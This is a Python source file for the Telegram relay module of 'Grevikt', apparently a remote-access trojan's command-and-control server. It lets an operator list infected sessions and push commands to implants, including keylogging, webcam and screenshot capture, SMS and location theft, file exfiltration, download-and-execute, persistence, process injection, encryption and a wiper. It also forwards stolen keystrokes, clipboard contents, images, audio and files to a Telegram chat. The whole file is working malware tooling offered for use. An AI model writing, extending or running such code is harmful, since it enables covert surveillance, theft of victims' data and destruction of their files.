import asyncio
import io
import logging
import os
import time

from telegram import Bot, Update
from telegram.constants import ParseMode
from telegram.error import Conflict
from telegram.ext import (
    Application, CommandHandler, ContextTypes,
)

log = logging.getLogger("grevikt.relay.telegram")

# Suppress the repeated full Conflict stacktrace — it's just noise when restarting
class _ConflictFilter(logging.Filter):
    def filter(self, record: logging.LogRecord) -> bool:
        msg = record.getMessage()
        if "Conflict" in msg or (record.exc_info and issubclass(record.exc_info[0], Conflict)):
            record.exc_info = None
            record.exc_text = None
            if record.levelno >= logging.ERROR:
                record.levelno = logging.WARNING
                record.levelname = "WARNING"
        return True

logging.getLogger("telegram.ext._utils.networkloop").addFilter(_ConflictFilter())

from ..secrets import get_secret
BOT_TOKEN = get_secret("TELEGRAM_RELAY_BOT_TOKEN")

MAX_MSG_LEN = 4000
MAX_FILE_SIZE = 50 * 1024 * 1024

TEXT_TAGS = {"KEYLOG", "CLIPBOARD", "RECON", "SMS", "LOCATION", "DEBUG", "SHELL"}
IMAGE_TAGS = {"SCREENSHOT", "WEBCAM", "CLIPBOARD_IMG", "CAMERA"}
AUDIO_TAGS = {"AUDIO"}

VALID_COMMANDS = {
    "recon", "shell", "screenshot", "webcam", "camera", "keylogger",
    "clipboard", "audio", "file_exfil", "sms", "location",
    "download_exec", "persistence", "remote_desktop",
    "process_inject", "toast", "selfdestruct",
    "encrypt", "wiper",
}


class TelegramRelay:
    def __init__(self):
        self.ready = False
        self.bot: Bot | None = None
        self._app: Application | None = None
        self._allowed_chats: set[str] = set()

    async def _refresh_allowed_chats(self):
        from .. import database as db
        self._allowed_chats = await db.get_all_telegram_chat_ids()

    async def _is_authorized(self, update: Update, reveal_id: bool = False) -> bool:
        chat_id = str(update.effective_chat.id)
        if chat_id in self._allowed_chats:
            return True
        await self._refresh_allowed_chats()
        if chat_id in self._allowed_chats:
            return True
        if reveal_id:
            await update.message.reply_text(
                f"This chat is not configured.\n\nYour chat ID: <code>{chat_id}</code>\n\n"
                "Paste this into Settings → Telegram Relay → Chat ID to authorize.",
                parse_mode=ParseMode.HTML)
        return False

    async def start(self):
        if not BOT_TOKEN:
            print("[!] Telegram relay disabled (no TELEGRAM_RELAY_BOT_TOKEN)")
            return

        self._app = Application.builder().token(BOT_TOKEN).build()
        self.bot = self._app.bot

        self._app.add_handler(CommandHandler("sessions", self._cmd_sessions))
        self._app.add_handler(CommandHandler("cmd", self._cmd_send))
        self._app.add_handler(CommandHandler("kill", self._cmd_kill))
        self._app.add_handler(CommandHandler("help", self._cmd_help))
        self._app.add_handler(CommandHandler("start", self._cmd_help))

        try:
            await self._app.initialize()
            # Evict any long-poll left open by a previous server instance.
            # Calling getUpdates with timeout=0 terminates the old session on
            # Telegram's side, preventing the "Conflict" error on startup.
            try:
                await self.bot.get_updates(offset=-1, limit=1, timeout=0)
            except Exception:
                pass
            await self._app.start()
            await self._app.updater.start_polling(drop_pending_updates=True)
            me = await self.bot.get_me()
            self.ready = True
            print(f"[+] Telegram relay bot connected as @{me.username} (polling)")
        except Exception as e:
            log.error(f"Telegram relay bot failed: {e}")
            self.ready = False

    async def stop(self):
        if self._app:
            try:
                if self._app.updater and self._app.updater.running:
                    await self._app.updater.stop()
                if self._app.running:
                    await self._app.stop()
                await self._app.shutdown()
            except Exception:
                pass
        self.ready = False

    # ── Incoming commands ──

    async def _cmd_sessions(self, update: Update, ctx: ContextTypes.DEFAULT_TYPE):
        if not await self._is_authorized(update):
            return
        from ..state import shell_sessions
        if not shell_sessions:
            await update.message.reply_text("No active sessions.")
            return

        lines = []
        for sid, s in shell_sessions.items():
            via = getattr(s, "via", "shell")
            age = int(time.time() - s.connected_at)
            mins = age // 60
            lines.append(f"<code>{_esc(sid)}</code> | {_esc(s.addr)} | {via} | {mins}m ago")

        msg = "<b>Active Sessions</b>\n" + "\n".join(lines[:20])
        if len(shell_sessions) > 20:
            msg += f"\n<i>...and {len(shell_sessions) - 20} more</i>"
        await update.message.reply_text(msg, parse_mode=ParseMode.HTML)

    async def _cmd_send(self, update: Update, ctx: ContextTypes.DEFAULT_TYPE):
        if not await self._is_authorized(update):
            return
        args = ctx.args or []
        if len(args) < 2:
            await update.message.reply_text(
                "Usage: /cmd <session> <command> [arg]\n"
                "Example: /cmd WIN11 screenshot")
            return

        session_query = args[0]
        cmd = args[1].lower()
        arg = " ".join(args[2:]) if len(args) > 2 else ""

        result = await self._send_session_command(session_query, cmd, arg)
        await update.message.reply_text(result)

    async def _cmd_kill(self, update: Update, ctx: ContextTypes.DEFAULT_TYPE):
        if not await self._is_authorized(update):
            return
        args = ctx.args or []
        if not args:
            await update.message.reply_text("Usage: /kill <session>")
            return

        from ..state import shell_sessions, close_session
        sid = self._resolve_session(args[0])
        if not sid:
            await update.message.reply_text(f"Session `{args[0]}` not found.")
            return
        await close_session(sid)
        await update.message.reply_text(f"Session {sid} closed.")

    async def _cmd_help(self, update: Update, ctx: ContextTypes.DEFAULT_TYPE):
        if not await self._is_authorized(update, reveal_id=True):
            return
        msg = (
            "<b>Grevikt Telegram Bot</b>\n\n"
            "/sessions — List active sessions\n"
            "/cmd &lt;session&gt; &lt;command&gt; [arg] — Send command\n"
            "/kill &lt;session&gt; — Close a session\n"
            "/help — This message\n\n"
            "<b>Valid commands:</b>\n"
            "<code>recon screenshot webcam shell keylogger "
            "clipboard audio sms location file_exfil "
            "download_exec persistence remote_desktop "
            "process_inject toast selfdestruct encrypt wiper</code>"
        )
        await update.message.reply_text(msg, parse_mode=ParseMode.HTML)

    # ── Command dispatch ──

    def _resolve_session(self, query: str) -> str | None:
        from ..state import shell_sessions
        if query in shell_sessions:
            return query
        for sid in shell_sessions:
            if query.lower() in sid.lower():
                return sid
        return None

    async def _send_session_command(self, session_query: str, cmd: str, arg: str = "") -> str:
        from ..state import (
            shell_sessions, http_sessions_rev, http_pending_cmds,
            http_shell_inputs, http_shell_outputs, broadcast_live,
        )

        cmd = cmd.strip().lower()
        if cmd not in VALID_COMMANDS:
            return f"Unknown command: {cmd}"

        sid = self._resolve_session(session_query)
        if not sid:
            return f"Session '{session_query}' not found."

        session = shell_sessions.get(sid)
        if not session:
            return f"Session '{sid}' no longer active."

        cmd_str = f"{cmd}:{arg}" if arg else cmd
        via = getattr(session, "via", "shell")

        try:
            if via == "http":
                http_sid = http_sessions_rev.get(sid)
                if http_sid:
                    prev = http_pending_cmds.get(http_sid, "")
                    http_pending_cmds[http_sid] = (prev + "\n" + cmd_str).strip() if prev else cmd_str
                    if cmd == "shell":
                        http_shell_inputs.setdefault(http_sid, [])
                        http_shell_outputs.setdefault(http_sid, asyncio.Queue())
                        await broadcast_live({"type": "shell_ready", "id": sid, "addr": session.addr})
                else:
                    return f"HTTP session '{sid}' has no mapped implant SID."
            elif via == "exfil":
                payload = f"<<<CMD:{cmd_str}>>>\n".encode()
                session.writer.write(payload)
                await session.writer.drain()
            else:
                payload = f"\x01C2:{cmd_str}\n".encode()
                session.writer.write(payload)
                await session.writer.drain()
        except (ConnectionResetError, BrokenPipeError, OSError) as e:
            return f"Session '{sid}' connection lost: {e}"

        return f"Sent '{cmd_str}' to {sid} (via {via})"

    # ── Outbound notifications ──

    async def send_exfil(self, conf: dict, tag: str, filename: str,
                         data: bytes, session_label: str, orig_path: str):
        chat_id = conf.get("chat_id")
        if not chat_id or not self.bot:
            return

        try:
            header = f"<b>{_esc(tag)}</b> from <code>{_esc(session_label)}</code>"
            if orig_path:
                header += f"\n<code>{_esc(orig_path)}</code>"

            if tag in TEXT_TAGS and len(data) < MAX_MSG_LEN:
                text = data.decode("utf-8", errors="replace")
                msg = f"{header}\n<pre>{_esc(text[:MAX_MSG_LEN])}</pre>"
                await self.bot.send_message(chat_id=chat_id, text=msg,
                                            parse_mode=ParseMode.HTML)

            elif tag in IMAGE_TAGS and len(data) <= MAX_FILE_SIZE:
                await self.bot.send_photo(chat_id=chat_id,
                                          photo=io.BytesIO(data),
                                          caption=header,
                                          parse_mode=ParseMode.HTML)

            elif tag in AUDIO_TAGS and len(data) <= MAX_FILE_SIZE:
                await self.bot.send_audio(chat_id=chat_id,
                                          audio=io.BytesIO(data),
                                          caption=header,
                                          filename=filename,
                                          parse_mode=ParseMode.HTML)

            elif len(data) <= MAX_FILE_SIZE:
                await self.bot.send_document(chat_id=chat_id,
                                             document=io.BytesIO(data),
                                             caption=header,
                                             filename=filename,
                                             parse_mode=ParseMode.HTML)
            else:
                await self.bot.send_message(
                    chat_id=chat_id,
                    text=f"{header}\n<i>File too large ({len(data)} bytes) — view on dashboard</i>",
                    parse_mode=ParseMode.HTML)

        except Exception as e:
            log.error(f"Telegram relay error: {e}")

    async def send_session_alert(self, conf: dict, session_id: str, addr: str):
        chat_id = conf.get("chat_id")
        if not chat_id or not self.bot:
            return

        try:
            msg = (f"<b>New session connected</b>\n"
                   f"ID: <code>{_esc(session_id)}</code>\n"
                   f"IP: <code>{_esc(addr)}</code>")
            await self.bot.send_message(chat_id=chat_id, text=msg,
                                        parse_mode=ParseMode.HTML)
        except Exception as e:
            log.error(f"Telegram session alert error: {e}")


def _esc(s: str) -> str:
    return s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
